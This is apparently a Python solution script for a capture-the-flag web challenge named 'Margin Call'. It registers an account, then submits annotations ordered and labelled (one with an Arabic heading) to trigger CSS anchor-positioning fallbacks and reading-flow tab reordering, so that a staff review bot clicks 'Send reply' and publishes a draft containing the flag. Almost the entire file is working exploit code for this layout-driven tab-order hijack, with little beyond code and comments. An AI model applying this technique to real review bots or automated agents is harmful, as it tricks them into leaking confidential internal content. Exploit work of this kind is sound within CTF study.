#!/usr/bin/env python3
"""Margin Call (web, id 70) — exploit du bot de revue via CSS reading-flow.

Principe :
  - On crée un compte client, un cas avec 6 annotations.
  - Le worker (Playwright, Chromium >= 143) ouvre /staff/cases/<id>, focalise
    #review-message, appuie sur Tab puis Entrée.
  - La barre d'actions (.action-tray) est ancrée (CSS anchor positioning) au
    DERNIER .context-pin de la page (dernière annotation, ordre DOM).
    Avec une grille dense et une dernière annotation placée dans la case
    en haut à droite, la position préférée « top right » déborde en haut :
    le fallback flip-block s'applique.
    La @container anchored(fallback: ...) passe alors .action-row en
    row-reverse, et reading-flow:flex-visual inverse l'ordre de tabulation :
    Tab depuis le textarea atteint « Send reply » (mode=publish) au lieu de
    « Save internal » (mode=draft).
  - Le bot publie donc le brouillon préparé côté staff, qui contient le flag,
    dans la conversation visible par le client.
"""
import re
import sys
import time
import secrets
import requests

BASE = "https://web-margin-call.challenges.bsides.shellmates.club"
SESSION = requests.Session()
SESSION.headers["User-Agent"] = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/148.0 Safari/537.36"


def token_from(html: str) -> str:
    m = re.search(r'name="token" value="([^"]+)"', html)
    if not m:
        raise RuntimeError("CSRF token introuvable")
    return m.group(1)


def get(path):
    r = SESSION.get(BASE + path, timeout=20)
    r.raise_for_status()
    return r


def post(path, data, allow_redirects=True):
    r = SESSION.post(BASE + path, data=data, timeout=20, allow_redirects=allow_redirects)
    return r


def main():
    username = "k_" + secrets.token_hex(5)
    password = "M4rginCall-" + secrets.token_hex(8)
    print(f"[*] Compte client : {username}")

    html = get("/register").text
    post("/register", {"username": username, "password": password, "token": token_from(html)})

    html = get("/cases/new").text
    r = post("/cases/new", {
        "subject": "Localization review",
        "source_lang": "en",
        "target_lang": "fr",
        "brief": "Please review the terminology and context of this localization case.",
        "token": token_from(html),
    }, allow_redirects=True)
    m = re.search(r"/cases/(\d+)", r.url)
    if not m:
        raise RuntimeError("Impossible de déterminer l'id du cas")
    case_id = int(m.group(1))
    print(f"[*] Cas créé : #{case_id}")

    # Ordre important pour la grille CSS (grid-auto-flow: row dense) :
    #   1) terminology (1 colonne) -> row1 col1
    #   2..5) source (2 colonnes) -> rangées suivantes
    #   6) context (1 colonne) -> grâce au dense, remplit row1 col2 !
    # Le dernier .context-pin (dernier dans le DOM) se retrouve alors tout en
    # haut (y ~ 121 < 166 = hauteur du tray), ce qui force le fallback flip-block.
    # Le dernier titre est en arabe : l'attribut dir="auto" du <header> passe en
    # RTL, la broche (.context-pin) est alors placée à DROITE de la carte
    # (x ~ 915). Avec hide-scrollbars (largeur de viewport 1000), le placement
    # ci-dessous à droite (x ~ 929 + 224 = 1153) déborde : flip-block seul ne
    # suffit plus, il faut aussi flip-inline -> fallback composite
    # « flip-block flip-inline » qui déclenche la @container anchored(...).
    annotations = [
        ("terminology", "Term one", "Short excerpt."),
        ("source", "Source one", "Short excerpt."),
        ("source", "Source two", "Short excerpt."),
        ("source", "Source three", "Short excerpt."),
        ("source", "Source four", "Short excerpt."),
        ("context", "نص عربي", "Short excerpt."),
    ]
    for kind, heading, excerpt in annotations:
        html = get(f"/cases/{case_id}").text
        post(f"/cases/{case_id}/annotations", {
            "heading": heading,
            "excerpt": excerpt,
            "kind": kind,
            "token": token_from(html),
        })
    print("[*] 6 annotations ajoutées (grille dense, dernière en haut à droite)")

    html = get(f"/cases/{case_id}").text
    post(f"/cases/{case_id}/submit", {"token": token_from(html)})
    print("[*] Cas soumis à la file de revue ; attente du bot...")

    deadline = time.time() + 90
    while time.time() < deadline:
        html = get(f"/cases/{case_id}").text
        m = re.search(r"shellmates\{[^}]+\}", html)
        if m:
            flag = m.group(0)
            print(f"[+] Flag récupéré : {flag}")
            return flag
        time.sleep(2)

    print("[-] Le flag n'est pas apparu dans la conversation du client (timeout).")
    return None


if __name__ == "__main__":
    flag = main()
    sys.exit(0 if flag else 1)
